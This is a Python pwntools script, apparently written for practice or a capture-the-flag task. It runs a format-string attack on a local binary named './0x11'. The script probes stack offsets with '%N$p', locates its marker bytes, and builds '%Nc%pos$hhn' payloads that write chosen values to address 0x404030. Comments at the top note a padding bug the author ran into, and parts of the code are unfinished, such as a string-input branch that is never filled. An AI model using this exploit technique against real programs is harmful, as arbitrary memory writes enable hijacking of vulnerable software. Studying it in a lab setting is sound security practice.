#just documenting problem i didn;t notice 
#The payload started to changing the value of the target but it was very strange at start , its no what i typed ...abs
#tearns out i am adding the padding first which is macking the '%Nc' type more numbers 

from pwn import *

address = 0x404030
padding = 96
padding_start = 96

context.log_level = 'error'  
let_list = {}
strint = int(input("[*] string or integer ? Type [1: for string | 2: for integer]"))
leftof_int = 0
if (strint == 2):
    word = int(input("[*] Enter the number: "))
    let_list[0] = word

print(let_list)

    # tring to save teh index
let_listx = let_list.copy()
temp_let = {}
for i in let_list:
    for a in let_list:
        if (a+1 == len(let_list)):
                break
        if (let_list[a] > let_list[a+1]):
            temp_let[a] =  let_list[a]
            let_list[a] =  let_list[a+1]
            let_list[a+1] = temp_let[a]
#end            


#Sending The Payload
def sender(payload):
        p = process("./0x11")
        p.sendline(payload)
        return p.recvall().decode()
#end

print("="*30 +"[Just a sec]"+ "="* 30)

#Calculatig and funding the offset 
enum_start = 6
def enum(pading):

    pay = ""
    for i in range(enum_start,20):
        pay += f"%{i}$p " 
        
    pay = pay.encode() 
    pay = b"B" * (pading - len(pay)) + pay + b"A" *8 

    print(" "*20 +"="*10 +"[Payload Structure]"+ "="* 10 +" "*20)

    print(pay)
    hunt_recv = sender(pay)
    hunt_split = hunt_recv.split("0x")
    return hunt_split 
#end

#filtering the output
def hunting(padding):

    hunt_split = enum(padding)
    for i,val in enumerate(hunt_split):
        if ("4141414141414141" in  val ):
            
            return padding , i

    if padding < (padding_start + 64):   
        return hunting(padding + 1)
    return None
#end

#Another enum fun
def plus(padplux):
    for i,val in enumerate(hunting(padplux)):
        res[i] = val
    print(f"[++++] FOUND payload length: {res[0]}   | And offset is : {res[1]+enum_start -1 }")


#making the payload
def pay(pos):
    
    pay = ""
    c_index = let_list[0]
    b = 0

    used_indices = set()  
    if(strint == 2):
        pay += f"%{let_list[0]}c%{pos}$n"
        return pay.encode()

       
    for i,ch in enumerate(let_list.values()):
        for b,bh in enumerate(let_listx.values()):
            if (b in used_indices ):
                continue

            if bh == let_list[i]:
                used_indices.add(b)
                if i == 0 :
                    pay += f"%{let_list[i]}c%{pos+b}$hhn"
                else:

                    if (ch - c_index) == 0:

                        delta = ch - c_index 
                        pay += f"%{pos +b}$hhn"
                        c_index += delta
                        continue
                    delta = ch - c_index 
                    pay += f"%{ch - c_index}c%{pos+b}$hhn"
                    c_index += delta
                break
            
    return pay.encode()

def pay_mak(pos):
    payload = pay(pos)

    if (len(payload) > padding):
        plus(len(payload))
        #this was causing the problems 
        # just reverse payload before A
    payload =  payload + b"A"*(res[0] - len(payload)) 

    for i in let_list:
        payload +=  p64(address + i)

    print("="*35 + "[+]Sending the payload :" + "="*35)
    print(payload)
    print("="*80)
    p = process("./0x11")
    p.sendline(payload)
    print(" " * 20 +"["+"="*20 + "Program outPut " + "="*20 + "]" )

    print(p.recvall())
    

res = {}
plus(padding)

pay_mak(res[1]+enum_start - 1)
pay(res[1]+enum_start -1)
print("="*40)

